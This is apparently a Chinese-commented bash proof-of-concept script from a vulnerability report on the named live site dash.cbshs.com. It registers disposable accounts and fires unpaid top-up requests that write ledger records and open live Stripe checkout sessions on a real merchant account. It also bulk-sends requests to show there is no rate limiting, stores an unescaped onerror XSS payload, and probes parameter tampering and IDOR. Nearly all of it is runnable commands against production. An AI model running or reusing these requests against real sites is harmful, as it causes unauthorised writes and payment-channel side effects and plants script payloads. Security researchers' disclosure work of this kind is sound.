#!/usr/bin/env bash
# dash.cbshs.com —— POST /api/balance/topup 无支付凭证写入 PreTopup 账本记录，
#                    并为真实 Stripe 商户账户生成 cs_live_* 活体 Checkout Session
# 前置：零凭据；curl 8.x；全程 --noproxy '*' 直连（走代理会改写响应，必假阴性）
# 用法：改 H 与 P 后 bash 本脚本；每步输出都要看，别跳过对照步
# 注意：所有写操作只打本轮自建的一次性账号，不碰他人数据

H='https://dash.cbshs.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
TS=$(date +%s%3N)                 # 13 位毫秒，必须与服务器时间对齐（否则注册失败）
U="kbtopup${TS}"                  # 一次性用户名
P='<PASSWORD>'                    # 自建初始口令
J="cj_${TS}.txt"

c(){ curl -sk --noproxy '*' -A "$UA" "$@"; }

echo "===== 1) 零验证注册（无验证码 / 无邮箱验证）"
echo "      判据：200 {\"c\":0,...,\"roles\":[\"chat.free\",\"user\"]} + Set-Cookie GMITM_token / GMITM_uname"
c -c "$J" -D - -X POST "$H/api/account/register?ts=$TS" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U\",\"password\":\"$P\",\"email\":\"$U@mailinator.com\"}" ; echo

TOK=$(awk '$6=="GMITM_token"{print $7}' "$J")
UN=$(awk '$6=="GMITM_uname"{print $7}' "$J")
CK="GMITM_token=${TOK}; GMITM_uname=${UN}"
echo "-- 双 Cookie 缺一即 401；token 里的 | 后缀必须原样回放"

echo
echo "===== 2) 基线：确认零余额（未支付任何款项）"
echo "      判据：\"remain\":0 且 \"lastBalanceId\":0"
c "$H/api/balance/status?wallet=Main" -H "Cookie: $CK" ; echo

echo
echo "===== 3) 主判据：无任何支付凭证写入账本 + 生成真实 Stripe 活体会话"
echo "      判据（两个硬证据缺一不可）："
echo "        a) \"id\":<自增整数> 且 \"type\":\"PreTopup\" 持久化落库"
echo "        b) \"ext\".raw.relateId 以 cs_live_ 开头、url 指向 checkout.stripe.com、status=open"
echo "      注意：本后端失败也回 {\"c\":0}，只凭 c:0 判成立是误判"
c -X POST "$H/api/balance/topup?amount=20&amp;method=alipay&amp;desc=kbprobe" -H "Cookie: $CK" ; echo

echo
echo "===== 4) 无频率限制 / 无 CSRF token：连发，id 单调自增、remain 恒 0.00、无 429"
for i in 1 2 3 4 5; do
  printf 'req %s -> ' "$i"
  c -X POST "$H/api/balance/topup?amount=20&amp;method=alipay&amp;desc=bulk${i}" -H "Cookie: $CK" \
    | grep -o '"id":[0-9]*\|"remain":[0-9.]*\|"type":"[A-Za-z]*"' | tr '\n' ' ' ; echo
  sleep 1
done

echo
echo "===== 5) note（desc）自由文本原样落库 + 原样回读"
echo "      判据：写入与 history 回读均出现未转义的 <img src=x onerror=alert(1)>"
c -X POST "$H/api/balance/topup?amount=20&amp;method=alipay&amp;desc=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E" \
  -H "Cookie: $CK" ; echo
echo "-- GET /api/balance/history?wallet=Main 回读："
c "$H/api/balance/history?wallet=Main" -H "Cookie: $CK" ; echo

echo
echo "===== 6) method 白名单矩阵"
echo "      期望：alipay/wechat/card -> c:0 且各自返回独立 cs_live_*"
echo "            balance/wxpay/usdt/paypal -> {\"c\":500,\"msg\":\"不支持的支付方式\"}"
echo "            crypto -> 500 且超时报错泄露第三方网关域名/出口 IP"
for m in alipay wechat card balance wxpay usdt paypal crypto; do
  printf '%-8s -> ' "$m"
  c -X POST "$H/api/balance/topup?amount=1&amp;method=$m&amp;desc=m_$m" -H "Cookie: $CK" \
    | grep -o 'cs_live_[A-Za-z0-9]\{8\}\|"msg":"[^"]*"' | head -1 ; echo
  sleep 1
done

echo
echo "===== 7) 参数篡改证伪（期望全部无赋值效果）"
echo "      期望：type 恒 PreTopup、wallet 恒 Main、op/username 恒当前会话用户、remain 恒 0.00"
c -X POST "$H/api/balance/topup?amount=20&amp;method=alipay&amp;desc=forge&amp;type=Topup&amp;remain=9999&amp;freezeRemain=0&amp;status=paid&amp;op=admin&amp;username=admin&amp;wallet=Invite" \
  -H "Cookie: $CK" ; echo

echo
echo "===== 8) 访问控制证伪（无 IDOR）"
echo "      期望：他人/不存在的 id -> {\"c\":500,\"msg\":\"账单不存在\"}；仅本人 id 返回「未完成支付」"
for id in 1 20280000 99999999; do
  printf 'id=%-10s -> ' "$id"
  c "$H/api/balance/topup/status?id=$id" -H "Cookie: $CK" ; echo
done

echo
echo "===== 结论口径（别写过头）"
echo "  成立：零支付凭证 → PreTopup 账本记录持久化（id 自增可推断全站账本规模）+ 真实 Stripe 商户账户被创建 cs_live_* 活体会话；"
echo "        无频控/无 CSRF token；note 自由文本原样落库并原样进入账单历史与后台导出。"
echo "  不成立：余额/冻结额被改写；type 被篡改成 Topup；跨用户读取他人账单；直接资金损失。"
echo "  定级：medium（业务逻辑缺陷 + 真实支付渠道副作用，非资金盗取）。"